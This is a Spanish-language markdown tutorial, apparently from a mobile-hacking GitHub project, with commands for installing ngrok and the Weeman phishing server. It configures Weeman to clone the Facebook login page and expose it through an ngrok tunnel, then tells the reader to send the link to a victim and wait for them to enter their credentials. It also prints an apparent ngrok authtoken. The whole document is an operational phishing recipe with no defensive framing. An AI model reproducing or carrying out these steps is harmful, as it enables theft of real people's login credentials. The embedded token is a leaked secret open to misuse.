Weeman y Ngrok son herramientas para realizar ataques de phishing 

Weeman nos facilita tener un servidor HTTP para phishing en Python. Y ngrok garantiza la creación de túneles seguros a un servidor local.

### Instalacion de Ngrok (Multiplataforma Windows y Linux)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/3.png)

En Windows:

Descomprimir y ejecutar por consola:

``````console
ngrok authtoken 3boZuzYYwg1GJwNSp5EEE_6bwZHof7d6Mhwam96dyx7
``````
![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/4.png)



En Linux:
``````console
unzip /path/to/ngrok.zip
./ngrok authtoken 3boZuzYYwg1GJwNSp5EEE_6bwZHof7d6Mhwam96dyx7
``````



![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/1.png)



### Instalacion Weeman:

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/8.png)

``````console
git clone https://github.com/samyoyo/weeman.git
cd weeman 
chmod +x weeman.py 
python weeman.py
show
``````


### Iniciar servicio https puerto 8080:

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/5.png)

``````console

//ngrok http 80                    //Iniciar el servicio http
ngrok http -bind-tls=true 8080     

``````

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/6.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/7.png)


### Configuracion de Weeman:

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/9.png)

``````console
set url https://facebook.com
set action_url xxx_ngrok.io
set port 8080
run
````````


### Por ultimo, enviar la URL a la víctima y esperar a que abra ese enlace e inicie sesión con sus credenciales.


![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/10.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/11.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/12.png)

![](https://github.com/pollonegro/Hacking-of-mobile-devices-Project/blob/master/img/ngrok/13.png)



